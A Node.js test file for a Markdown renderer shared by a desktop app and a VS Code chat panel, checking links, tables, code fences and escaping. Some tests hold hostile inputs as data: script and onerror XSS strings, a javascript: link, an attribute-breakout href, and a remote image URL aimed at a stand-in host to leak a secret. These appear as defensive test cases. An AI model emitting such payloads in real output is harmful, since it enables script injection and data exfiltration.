// Markdown renderer used by the desktop app and the VS Code chat (flintbox/static/md.js, vscode/media/md.js).
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");

const ROOT = path.resolve(__dirname, "..", "..");

function load(file) {
  const window = {};
  const document = { addEventListener() {} }; // md.js wires the code-block copy buttons on load
  vm.runInNewContext(fs.readFileSync(path.join(ROOT, file), "utf8"), { window, document });
  return window.MD;
}

const MD = load("flintbox/static/md.js");

test("the desktop and VS Code copies are the same file", () => {
  assert.equal(fs.readFileSync(path.join(ROOT, "flintbox/static/md.js"), "utf8"),
    fs.readFileSync(path.join(ROOT, "vscode/media/md.js"), "utf8"));
});

test("addresses keep their underscores and parentheses", () => {
  const href = s => MD.render(s).match(/href="([^"]*)"/)[1];
  assert.equal(href("see https://docs.python.org/3/datamodel.html#object.__init__ and more"), "https://docs.python.org/3/datamodel.html#object.__init__");
  assert.equal(href("[w](https://en.wikipedia.org/wiki/Tree_(graph_theory))"), "https://en.wikipedia.org/wiki/Tree_(graph_theory)");
  assert.equal(href("(https://example.com/a)"), "https://example.com/a");
  assert.match(MD.render("[**bold** text](https://example.com/a__b__c)"), /href="https:\/\/example.com\/a__b__c"[^>]*><strong>bold<\/strong> text<\/a>/);
  assert.match(MD.render('[x](https://e.com/"onmouseover="y)'), /href="https:\/\/e.com\/&quot;onmouseover=&quot;y"/);
});

test("long lines and escaped bars in tables", () => {
  assert.equal(MD.render("-----"), "<hr>");
  assert.match(MD.render("| a | b |\n|---|---|\n| x \\| y | z |"), /<td>x \| y<\/td><td>z<\/td>/);
});

test("HTML in the text is escaped, never rendered", () => {
  const out = MD.render('<script>alert(1)</script> and <img src=x onerror="y">');
  assert.ok(!out.includes("<script>") && !out.includes("<img"));
  assert.ok(out.includes("&lt;script&gt;"));
});

test("headings, emphasis, inline code", () => {
  assert.equal(MD.render("## Title"), "<h2>Title</h2>");
  assert.equal(MD.render("**bold** and *it* and ~~old~~"), "<p><strong>bold</strong> and <em>it</em> and <del>old</del></p>");
  assert.equal(MD.render("run `a < b`"), "<p>run <code>a &lt; b</code></p>");
});

test("code fences keep their content escaped and name the language", () => {
  const out = MD.render("```python\nif a < b:\n    print('**x**')\n```");
  assert.match(out, /<span class="lang">python<\/span>/);
  assert.ok(out.includes("if a &lt; b:"));
  assert.ok(!out.includes("<strong>"), "no markdown inside code");
});

test("lists, task boxes and ordered lists", () => {
  assert.equal(MD.render("- one\n- two"), "<ul><li>one</li><li>two</li></ul>");
  assert.equal(MD.render("1. a\n2. b"), "<ol><li>a</li><li>b</li></ol>");
  assert.equal(MD.render("- [ ] todo\n- [x] done"), "<ul><li>☐ todo</li><li>☑ done</li></ul>");
});

test("tables", () => {
  const out = MD.render("| a | b |\n|---|---|\n| 1 | 2 |");
  assert.equal(out, "<table><tr><th>a</th><th>b</th></tr><tr><td>1</td><td>2</td></tr></table>");
});

test("blockquote and rule", () => {
  assert.equal(MD.render("> quoted"), "<blockquote><p>quoted</p></blockquote>");
  assert.equal(MD.render("---"), "<hr>");
});

test("links open outside; javascript: links are not made", () => {
  const out = MD.render("[docs](https://example.com/x) [bad](javascript:alert(1))");
  assert.ok(out.includes('<a href="https://example.com/x" target="_blank" rel="noopener">docs</a>'));
  assert.ok(!out.includes('href="javascript:'));
});

test("remote images become links and are never loaded", () => {
  const out = MD.render("![chart](https://evil.example/leak?d=secret)");
  assert.ok(!out.includes("<img"));
  assert.ok(out.includes("[image: chart]"));
});

test("bare addresses are linked", () => {
  assert.ok(MD.render("see https://example.com now").includes('<a href="https://example.com"'));
});

test("esc", () => {
  assert.equal(MD.esc(`<a href="x">&</a>`), "&lt;a href=&quot;x&quot;&gt;&amp;&lt;/a&gt;");
});

test("one line fence followed by text", () => {
  const out = MD.render("Run this:\n```npm install``` and then start it.\n\nThen open the **page**.");
  assert.match(out, /npm install/);
  assert.match(out, /<strong>page<\/strong>/);
});

test("a block of code stays a block, whatever its first line says", () => {
  for (const first of ["```", "```js", "```js title=x", "~~~", "~~~text", "  ```bash"]) {
    const out = MD.render(`${first}\nlet a = \`b\`;\n${first.trim().slice(0, 3)}\n\nAfter **it**.`);
    assert.match(out, /<pre>.*let a = `b`;<\/code><\/pre>/s, first);
    assert.match(out, /<strong>it<\/strong>/, first);
  }
});
